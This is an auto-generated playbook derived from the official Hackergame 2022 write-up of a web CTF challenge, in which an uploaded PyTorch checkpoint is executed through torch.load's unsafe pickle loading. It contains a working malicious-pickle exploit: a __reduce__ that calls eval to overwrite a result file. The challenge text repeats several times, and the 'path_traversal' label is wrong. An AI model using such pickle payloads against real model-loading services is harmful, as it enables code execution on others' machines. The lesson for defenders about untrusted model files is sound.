# 二次元神经网络

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CC88ABE65BF26B6B`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: official/二次元神经网络/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/official/二次元神经网络/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

题目分类：web 题目分值：250 天冷极了，下着雪，又快黑了。这是一年的最后一天——大年夜。在这又冷又黑的晚上，一个没有 GPU、没有 TPU 的小女孩，在街上缓缓地走着。她从家里出来的时候还带着捡垃圾捡来的 E3 处理器，但是有什么用呢？跑不动 Stable Diffusion，也跑不动 NovelAI。她也想用自己的处理器训练一个神经网络，生成一些二次元的图片。 于是她配置好了 PyTorch 1.9.1，定义了一个极其简单的模型，用自己收集的 10 张二次元图片和对应的标签开始了训练。 她在 CPU 上开始了第一个 epoch 的训练，loss 一直在下降，许多二次元图片重叠在一起，在向她眨眼睛。 她又开始了第二个 epoch，loss 越来越低，图片越来越精美，她的眼睛也越来越累，她的眼睛开始闭上了。 ... 第二天清晨，这个小女孩坐在墙角里，两腮通红，嘴上带着微笑。新年的太阳升起来了，照在她小小的尸体上。 人们发现她时才知道，她的模型在 10 张图片上过拟合了，几乎没有误差。 （完） 听完这个故事，你一脸的不相信：「这么简单的模型怎么可能没有误差呢？」，于是你开始复现这个二次元神经网络。

## Concept

题目分类：web 题目分值：250 天冷极了，下着雪，又快黑了。这是一年的最后一天——大年夜。在这又冷又黑的晚上，一个没有 GPU、没有 TPU 的小女孩，在街上缓缓地走着。她从家里出来的时候还带着捡垃圾捡来的 E3 处理器，但是有什么用呢？跑不动 Stable Diffusion，也跑不动 NovelAI。她也想用自己的处理器训练一个神经网络，生成一些二次元的图片。 于是她配置好了 PyTorch 1.9.1，定义了一个极其简单的模型，用自己收集的 10 张二次元图片和对应的标签开始了训练。 她在 CPU 上开始了第一个 epoch 的训练，loss 一直在下降，许多二次元图片重叠在一起，在向她眨眼睛。 她又开始了第二个 epoch，loss 越来越低，图片越来越精美，她的眼睛也越来越累，她的眼睛开始闭上了。 ... 第二天清晨，这个小女孩坐在墙角里，两腮通红，嘴上带着微笑。新年的太阳升起来了，照在她小小的尸体上。 人们发现她时才知道，她的模型在 10 张图片上过拟合了，几乎没有误差。 （完） 听完这个故事，你一脸的不相信：「这么简单的模型怎么可能没有误差呢？」，于是你开始复现这个二次元神经网络。

## Objective

Reproduce the documented solution for 二次元神经网络 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 题目描述
- 题解
- 题解 (command 2)
- 题解 (command 3)

## Tools

python

## Phases

### analysis: 题目描述

题目分类：web 题目分值：250 天冷极了，下着雪，又快黑了。这是一年的最后一天——大年夜。在这又冷又黑的晚上，一个没有 GPU、没有 TPU 的小女孩，在街上缓缓地走着。她从家里出来的时候还带着捡垃圾捡来的 E3 处理器，但是有什么用呢？跑不动 Stable Diffusion，也跑不动 NovelAI。她也想用自己的处理器训练一个神经网络，生成一些二次元的图片。 于是她配置好了 PyTorch 1.9.1，定义了一个极其简单的模型，用自己收集的 10 张二次元图片和对应的标签开始了训练。 她在 CPU 上开始了第一个 epoch 的训练，loss 一直在下降，许多二次元图片重叠在一起，在向她眨眼睛。 她又开始了第二个 epoch，loss 越来越低，图片越来越精美，她的眼睛也越来越累，她的眼睛开始闭上了。 ... 第二天清晨，这个小女孩坐在墙角里，两腮通红，嘴上带着微笑。新年的太阳升起来了，照在她小小的尸体上。 人们发现她时才知道，她的模型在 10 张图片上过拟合了，几乎没有误差。 （完） 听完这个故事，你一脸的不相信：「这么简单的模型怎么可能没有误差呢？」，于是你开始复现这个二

Documented artifact:
SimpleGenerativeModel(
  (tag_encoder): TagEncoder(
    (embedding): Embedding(63, 8, padding_idx=0)
  )
  (model): Sequential(
    (0): Linear(in_features=16, out_features=8, bias=True)
    (1): ReLU()
    (2): Linear(in_features=8, out_features=8, bias=True)
    (3): ReLU()
    (4): Linear(in_features=8, out_features=64 * 64 * 3, bias=True)
    (5): Tanh()
  )
)

### analysis: 题解

tl;dr: 这道题目是 web 题，漏洞点在于 torch.load 调用了 pickle 模块，加载模型参数的过程是不安全的，通过构造特定的文件，可以达成任意命令执行。 之所以出这道题，是因为最近各种图片生成模型很火，有很多人可能会从网上下载一些模型，然后在自己电脑、实验室的服务器等地方 load and run，其实这是非常危险的，查看 PyTorch 的 文档 也能看到 Only load data you trust 的警告。 从网站上得到附件 2d_model.zip 后，根据说明可以尝试上传 checkpoint/model.pt，这是一个稍微训练了一下的网络参数，结果不是很好，所以大概会得到类似的提示： 最大误差：0.05549 > 0.0005，没有达到要求。每张图片的误差（loss 值）：0.01418, 0.01349, 0.05549, 0.00977, 0.01611, 0.01215, 0.02244, 0.03020, 0.02355, 0.01839 接下来根据题目的提示「上传模型后将会由 infer.py 运行」，可以重点分析 infer.py 的内容

```python
model.load_state_dict(torch.load(pt_file, map_location="cpu"))
```

### analysis: 题解 (command 2)

tl;dr: 这道题目是 web 题，漏洞点在于 torch.load 调用了 pickle 模块，加载模型参数的过程是不安全的，通过构造特定的文件，可以达成任意命令执行。 之所以出这道题，是因为最近各种图片生成模型很火，有很多人可能会从网上下载一些模型，然后在自己电脑、实验室的服务器等地方 load and run，其实这是非常危险的，查看 PyTorch 的 文档 也能看到 Only load data you trust 的警告。 从网站上得到附件 2d_model.zip 后，根据说明可以尝试上传 checkpoint/model.pt，这是一个稍微训练了一下的网络参数，结果不是很好，所以大概会得到类似的提示： 最大误差：0.05549 > 0.0005，没有达到要求。每张图片的误差（loss 值）：0.01418, 0.01349, 0.05549, 0.00977, 0.01611, 0.01215, 0.02244, 0.03020, 0.02355, 0.01839 接下来根据题目的提示「上传模型后将会由 infer.py 运行」，可以重点分析 infer.py 的内容

```python
json.dump({"gen_imgs_b64": gen_imgs}, open("/tmp/result.json", "w"))
```

### analysis: 题解 (command 3)

tl;dr: 这道题目是 web 题，漏洞点在于 torch.load 调用了 pickle 模块，加载模型参数的过程是不安全的，通过构造特定的文件，可以达成任意命令执行。 之所以出这道题，是因为最近各种图片生成模型很火，有很多人可能会从网上下载一些模型，然后在自己电脑、实验室的服务器等地方 load and run，其实这是非常危险的，查看 PyTorch 的 文档 也能看到 Only load data you trust 的警告。 从网站上得到附件 2d_model.zip 后，根据说明可以尝试上传 checkpoint/model.pt，这是一个稍微训练了一下的网络参数，结果不是很好，所以大概会得到类似的提示： 最大误差：0.05549 > 0.0005，没有达到要求。每张图片的误差（loss 值）：0.01418, 0.01349, 0.05549, 0.00977, 0.01611, 0.01215, 0.02244, 0.03020, 0.02355, 0.01839 接下来根据题目的提示「上传模型后将会由 infer.py 运行」，可以重点分析 infer.py 的内容

```python
import io
import json
import base64

import torch
import matplotlib
import matplotlib.image

# 加载正确答案
PIXEL_FILE="../files/dataset/pixels_10.pt"
predictions = torch.load(PIXEL_FILE, map_location="cpu")

# 生成 base64 格式的数据
gen_imgs = []
for i in range(10):
    out_io = io.BytesIO()
    matplotlib.image.imsave(out_io, predictions[i].numpy(), format="png")
    png_b64 = base64.b64encode(out_io.getvalue()).decode()
    gen_imgs.append(png_b64)

content = json.dumps({"gen_imgs_b64": gen_imgs})

# 构造要执行的 python 代码
args = "open('/tmp/result.json', 'w').write('" + content.replace('\\', '\\\\').replace("'", "\\'") + "')"

# 通过 __reduce__ 方法执行 python 代码
class Exploit(object):
    def __reduce__(self):
        return (eval, (args,))

torch.save(Exploit(), "model_exp.pt")
```

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `official/二次元神经网络/README.md`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/official/二次元神经网络/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
